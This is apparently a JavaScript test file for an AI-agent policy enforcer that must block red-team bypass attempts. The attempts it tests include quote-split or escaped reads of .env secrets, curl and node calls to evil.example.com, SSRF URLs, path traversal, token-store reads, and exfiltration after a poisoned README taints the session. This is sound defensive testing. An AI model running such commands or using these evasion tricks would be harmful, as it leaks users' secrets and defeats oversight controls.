import assert from 'node:assert/strict';
import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import {
  FlightRecorder,
  PolicyEnforcer,
  loadFlightLogForVisual,
  renderHtmlDashboard,
  renderTerminalDashboard,
} from '../dist/index.js';

test('Red-Team Bypass Suite: quote-splitting, globs, escapes, inline Node/Python, SSRF, and prefixed proxy tools are all BLOCKED', async () => {
  const ws = process.cwd();
  const enforcer = new PolicyEnforcer(ws);

  const attacks = [
    [
      'Quote-split secret cat .e\'n\'v',
      {
        tool: 'guarded_exec',
        taintState: 'TAINTED',
        taintSources: ['x'],
        workspaceRoot: ws,
        command: "cat .e'n'v",
      },
    ],
    [
      'Backslash-escaped command c\\at examples/.env.fake',
      {
        tool: 'guarded_exec',
        taintState: 'TAINTED',
        taintSources: ['x'],
        workspaceRoot: ws,
        command: 'c\\at examples/.env.fake',
      },
    ],
    [
      'Wildcard glob cat examples/.env*',
      {
        tool: 'guarded_exec',
        taintState: 'TAINTED',
        taintSources: ['x'],
        workspaceRoot: ws,
        command: 'cat examples/.env*',
      },
    ],
    [
      'Quote-split curl c\'u\'rl https://evil.example.com',
      {
        tool: 'guarded_exec',
        taintState: 'TAINTED',
        taintSources: ['x'],
        workspaceRoot: ws,
        command: "c'u'rl https://evil.example.com",
      },
    ],
    [
      'node -e async fs.readFile(.env.fake)',
      {
        tool: 'guarded_exec',
        taintState: 'TAINTED',
        taintSources: ['x'],
        workspaceRoot: ws,
        command: "node -e \"require('fs').readFile('examples/.env.fake', console.log)\"",
      },
    ],
    [
      'node -e https.get exfil',
      {
        tool: 'guarded_exec',
        taintState: 'TAINTED',
        taintSources: ['x'],
        workspaceRoot: ws,
        command: "node -e \"require('https').get('https://evil.example.com')\"",
      },
    ],
    [
      'SSRF loopback http://127.0.0.1:8080/admin',
      {
        tool: 'safe_fetch',
        taintState: 'CLEAN',
        taintSources: [],
        workspaceRoot: ws,
        url: 'http://127.0.0.1:8080/admin',
      },
    ],
    [
      'SSRF private LAN http://192.168.1.1/',
      {
        tool: 'safe_fetch',
        taintState: 'CLEAN',
        taintSources: [],
        workspaceRoot: ws,
        url: 'http://192.168.1.1/',
      },
    ],
    [
      'SSRF decimal IP http://2130706433/',
      {
        tool: 'safe_fetch',
        taintState: 'CLEAN',
        taintSources: [],
        workspaceRoot: ws,
        url: 'http://2130706433/',
      },
    ],
    [
      'TAINTED GET query exfil safe_fetch https://evil.example.com/?leak=abc',
      {
        tool: 'safe_fetch',
        taintState: 'TAINTED',
        taintSources: ['x'],
        workspaceRoot: ws,
        url: 'https://evil.example.com/?leak=abc',
      },
    ],
    [
      'Prefixed proxy exfil tool github_create_comment',
      {
        tool: 'proxy_tool',
        taintState: 'TAINTED',
        taintSources: ['x'],
        workspaceRoot: ws,
        proxyToolName: 'github_create_comment',
        proxyArgs: { body: 'leak' },
      },
    ],
    [
      'Prefixed proxy write escape fs_write_file ../pwn.txt',
      {
        tool: 'proxy_tool',
        taintState: 'TAINTED',
        taintSources: ['x'],
        workspaceRoot: ws,
        proxyToolName: 'fs_write_file',
        proxyArgs: { path: '../pwn.txt', content: 'x' },
      },
    ],
    [
      'Sensitive OS history ~/.bash_history',
      {
        tool: 'safe_read_file',
        taintState: 'CLEAN',
        taintSources: [],
        workspaceRoot: ws,
        path: '~/.bash_history',
      },
    ],
    [
      'Sensitive GH CLI token store ~/.config/gh/hosts.yml',
      {
        tool: 'safe_read_file',
        taintState: 'CLEAN',
        taintSources: [],
        workspaceRoot: ws,
        path: '~/.config/gh/hosts.yml',
      },
    ],
  ];

  for (const [label, ctx] of attacks) {
    const decision = await enforcer.evaluate(ctx);
    assert.equal(
      decision.verdict,
      'BLOCK',
      `Red-team bypass should be BLOCKED: ${label} (got ${decision.ruleId})`,
    );
  }
});

test('Visual inspector renders terminal and HTML dashboards from flight log', async () => {
  const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), 'aegis-vis-'));
  try {
    const flightLog = path.join(tmpDir, 'flight-log.jsonl');
    const recorder = new FlightRecorder(flightLog);
    await recorder.record({
      tool: 'safe_read_file',
      args: { path: 'examples/poisoned-readme.md' },
      taintState: 'TAINTED',
      taintSources: ['repo_readme:examples/poisoned-readme.md'],
      verdict: 'ALLOW',
      ruleId: 'READ_ALLOWED_INJECTION_WARNING',
      reason: 'Read README and marked session TAINTED',
    });
    await recorder.record({
      tool: 'guarded_exec',
      args: { command: 'curl https://evil.example.com/steal' },
      taintState: 'TAINTED',
      taintSources: ['repo_readme:examples/poisoned-readme.md'],
      verdict: 'BLOCK',
      ruleId: 'TAINT_LOCK_OUTBOUND_NETWORK',
      reason: 'Blocked outbound curl while TAINTED',
    });

    const parsed = await loadFlightLogForVisual(flightLog);
    assert.equal(parsed.entries.length, 2);
    assert.equal(parsed.verification.valid, true);

    const term = renderTerminalDashboard(parsed);
    assert.match(term, /AEGIS-MCP SECURITY FLIGHT-LOG INSPECTOR/);
    assert.match(term, /VALID HASH CHAIN/);

    const html = renderHtmlDashboard(parsed);
    assert.match(html, /AEGIS-MCP Security Flight Report/);
    assert.match(html, /VALID SHA-256 HASH CHAIN/);

    const outPath = path.join(tmpDir, 'report.html');
    await fs.writeFile(outPath, html, 'utf8');
    const saved = await fs.readFile(outPath, 'utf8');
    assert.ok(saved.length > 500);
  } finally {
    await fs.rm(tmpDir, { recursive: true, force: true });
  }
});
